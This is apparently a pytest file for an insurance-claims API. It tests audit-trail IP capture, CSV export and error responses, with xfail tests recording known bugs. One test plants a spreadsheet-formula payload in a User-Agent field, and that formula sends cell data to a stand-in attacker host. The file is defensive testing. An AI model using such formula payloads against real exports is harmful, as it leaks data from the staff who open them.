"""Audit-trail forensics, CSV export, and the HTTP error envelope.

The audit row's ``ip_address`` is an ``INET`` column filled from the client's
``X-Forwarded-For``; a value Postgres rejects fails the whole audited write. The
CSV export goes to compliance staff who open it in spreadsheet software. Error
responses must always use the ``{success, data, meta, error}`` envelope.
"""

from __future__ import annotations

import csv
import io
import uuid
from datetime import UTC, datetime
from types import SimpleNamespace

import pytest
from fastapi.testclient import TestClient

from app.api.deps import get_current_user
from app.core import request_context
from app.core.database import get_db
from app.core.exceptions import NotFoundError
from app.main import _client_ip, _parse_request_id, app
from app.models.audit import AuditLog
from app.models.enums import UserRole
from app.services import audit_service, payment_service
from tests.test_claim_access import FakeSession, make_user


# --------------------------------------------------------------------------- #
# IP capture                                                                   #
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        (None, None),
        ("", None),
        ("   ", None),
        ("unknown", None),
        ("UNKNOWN", None),
        ("203.0.113.7", "203.0.113.7"),
        (" 203.0.113.7 , 10.0.0.2, 10.0.0.1", "203.0.113.7"),
        ("2001:db8::1", "2001:db8::1"),
    ],
)
def test_serialize_ip_keeps_usable_addresses(raw: str | None, expected: str | None) -> None:
    assert audit_service._serialize_ip(raw) == expected


@pytest.mark.xfail(
    strict=True,
    reason="BUG: _serialize_ip passes any string through. A client-supplied "
    "'X-Forwarded-For: garbage' (Nginx appends, so the left-most hop stays the "
    "client's) reaches the INET column and Postgres rejects the INSERT, so every "
    "audited write on that request fails - including the commit=True "
    "auth.login_failed row, letting brute-force attempts go unaudited.",
)
@pytest.mark.parametrize("raw", ["not-an-ip", "<script>", "1.2.3.4.5", "999.1.1.1"])
def test_serialize_ip_drops_values_inet_would_reject(raw: str) -> None:
    assert audit_service._serialize_ip(raw) is None


def _request(headers: dict[str, str], host: str | None = "198.51.100.9"):
    return SimpleNamespace(
        headers=headers, client=SimpleNamespace(host=host) if host else None
    )


def test_client_ip_prefers_left_most_forwarded_hop() -> None:
    req = _request({"X-Forwarded-For": "203.0.113.7, 10.0.0.1"})
    assert _client_ip(req) == "203.0.113.7"  # type: ignore[arg-type]


def test_client_ip_falls_back_to_socket_peer() -> None:
    assert _client_ip(_request({})) == "198.51.100.9"  # type: ignore[arg-type]
    assert _client_ip(_request({}, host=None)) is None  # type: ignore[arg-type]


def test_request_id_is_reused_only_when_it_is_a_uuid() -> None:
    rid = uuid.uuid4()
    assert _parse_request_id(str(rid)) == rid
    assert isinstance(_parse_request_id("abc"), uuid.UUID)
    assert isinstance(_parse_request_id(None), uuid.UUID)


async def test_record_stamps_request_context_and_scrubs_values() -> None:
    actor = make_user(UserRole.manager)
    rid = uuid.uuid4()
    request_context.set_request_context(
        request_id=rid, ip_address="203.0.113.7, 10.0.0.1", user_agent="pytest/1"
    )
    try:
        db = FakeSession(None)
        entry = await audit_service.record(
            db,
            action="user.updated",
            entity_type="user",
            entity_id=actor.id,
            actor=actor,
            old_value={"password": "x", "nested": {"ssn_last4": "1234"}},
            new_value={"email": "a@example.com"},
        )
    finally:
        request_context.clear_request_context()

    assert entry.actor_id == actor.id
    assert entry.actor_role == UserRole.manager
    assert entry.ip_address == "203.0.113.7"
    assert entry.user_agent == "pytest/1"
    assert entry.request_id == rid
    assert entry.old_value == {"password": "[REDACTED]", "nested": {"ssn_last4": "[REDACTED]"}}
    assert db.commits == 0  # lands in the caller's transaction


async def test_failure_path_record_commits_on_its_own() -> None:
    db = FakeSession(None)
    await audit_service.record(
        db,
        action="auth.login_failed",
        entity_type="user",
        entity_id=audit_service.ANONYMOUS_ENTITY_ID,
        commit=True,
    )
    assert db.commits == 1


# --------------------------------------------------------------------------- #
# CSV export                                                                   #
# --------------------------------------------------------------------------- #
class _Result:
    def __init__(self, rows: list[tuple]) -> None:
        self.rows = rows

    def all(self) -> list[tuple]:
        return self.rows


class ExportSession:
    def __init__(self, rows: list[tuple]) -> None:
        self.rows = rows

    async def execute(self, _stmt) -> _Result:
        return _Result(self.rows)


def _entry(**overrides) -> AuditLog:
    fields = {
        "id": uuid.uuid4(),
        "created_at": datetime(2026, 12, 1, 9, 30, tzinfo=UTC),
        "actor_id": uuid.uuid4(),
        "actor_role": UserRole.manager,
        "action": "claim.approved",
        "entity_type": "claim",
        "entity_id": uuid.uuid4(),
        "old_value": {"status": "assigned"},
        "new_value": {"status": "approved"},
        "ip_address": "203.0.113.7",
        "user_agent": "Mozilla/5.0",
        "request_id": uuid.uuid4(),
    }
    fields.update(overrides)
    return AuditLog(**fields)


async def test_export_writes_header_and_one_row_per_entry() -> None:
    entry = _entry()
    anonymous = _entry(actor_id=None, actor_role=None, ip_address=None, request_id=None)
    text = await audit_service.export_csv(
        ExportSession([(entry, "boss@example.com", "B", "Oss"), (anonymous, None, None, None)])
    )
    rows = list(csv.reader(io.StringIO(text)))
    assert rows[0][:6] == [
        "id", "created_at", "actor_id", "actor_email", "actor_role", "action"
    ]
    assert len(rows) == 3
    assert rows[1][3] == "boss@example.com"
    assert rows[1][4] == "manager"
    assert rows[1][5] == "claim.approved"
    assert rows[2][2] == "" and rows[2][3] == "" and rows[2][4] == ""


@pytest.mark.xfail(
    strict=True,
    reason="BUG: CSV/formula injection. export_csv writes attacker-controlled cells "
    "(User-Agent from any failed login, emails, JSON values) verbatim; a cell "
    "starting with = + - @ runs as a formula when a manager opens the export.",
)
async def test_export_neutralises_spreadsheet_formulas() -> None:
    payload = '=HYPERLINK("http://evil.example/?d="&A1,"click")'
    entry = _entry(actor_id=None, actor_role=None, action="auth.login_failed",
                   user_agent=payload)
    text = await audit_service.export_csv(ExportSession([(entry, None, None, None)]))
    cells = [c for row in csv.reader(io.StringIO(text)) for c in row]
    assert not any(c[:1] in {"=", "+", "-", "@"} for c in cells)


# --------------------------------------------------------------------------- #
# Error envelope over HTTP                                                     #
# --------------------------------------------------------------------------- #
@pytest.fixture
def client():
    async def _db():
        yield FakeSession(None)

    app.dependency_overrides[get_db] = _db
    yield TestClient(app)
    app.dependency_overrides.clear()


def _assert_envelope(body: dict, code: str) -> None:
    assert body["success"] is False
    assert body["data"] is None
    assert body["error"]["code"] == code
    assert body["error"]["message"]


def test_missing_token_uses_envelope(client: TestClient) -> None:
    resp = client.get("/api/v1/claims")
    assert resp.status_code == 401
    _assert_envelope(resp.json(), "HTTP_ERROR")


@pytest.mark.xfail(
    strict=True,
    reason="BUG (low): http_exception_handler rebuilds the response without "
    "exc.headers, so the WWW-Authenticate challenge set by deps._unauthorized "
    "(and e.g. Allow on 405) never reaches the client.",
)
def test_401_keeps_the_bearer_challenge_header(client: TestClient) -> None:
    resp = client.get("/api/v1/claims")
    assert resp.headers.get("WWW-Authenticate") == "Bearer"


def test_role_denial_uses_envelope(client: TestClient) -> None:
    app.dependency_overrides[get_current_user] = lambda: make_user(UserRole.customer)
    resp = client.get("/api/v1/audit")
    assert resp.status_code == 403
    _assert_envelope(resp.json(), "HTTP_ERROR")


def test_validation_error_uses_envelope(client: TestClient) -> None:
    app.dependency_overrides[get_current_user] = lambda: make_user(UserRole.customer)
    resp = client.post("/api/v1/claims", json={"policy_id": "nope"})
    assert resp.status_code == 422
    body = resp.json()
    _assert_envelope(body, "VALIDATION_ERROR")
    assert body["error"]["details"]["errors"]


def test_app_error_keeps_its_code_and_status(
    client: TestClient, monkeypatch: pytest.MonkeyPatch
) -> None:
    async def _missing(*_a, **_k):
        raise NotFoundError("Payment not found.", code="PAYMENT_NOT_FOUND")

    monkeypatch.setattr(payment_service, "get_payment_read", _missing)
    app.dependency_overrides[get_current_user] = lambda: make_user(UserRole.agent)
    resp = client.get(f"/api/v1/payments/{uuid.uuid4()}")
    assert resp.status_code == 404
    _assert_envelope(resp.json(), "PAYMENT_NOT_FOUND")


def test_request_id_is_echoed_or_minted(client: TestClient) -> None:
    rid = str(uuid.uuid4())
    assert client.get("/", headers={"X-Request-ID": rid}).headers["X-Request-ID"] == rid
    minted = client.get("/", headers={"X-Request-ID": "not-a-uuid"}).headers["X-Request-ID"]
    assert uuid.UUID(minted)
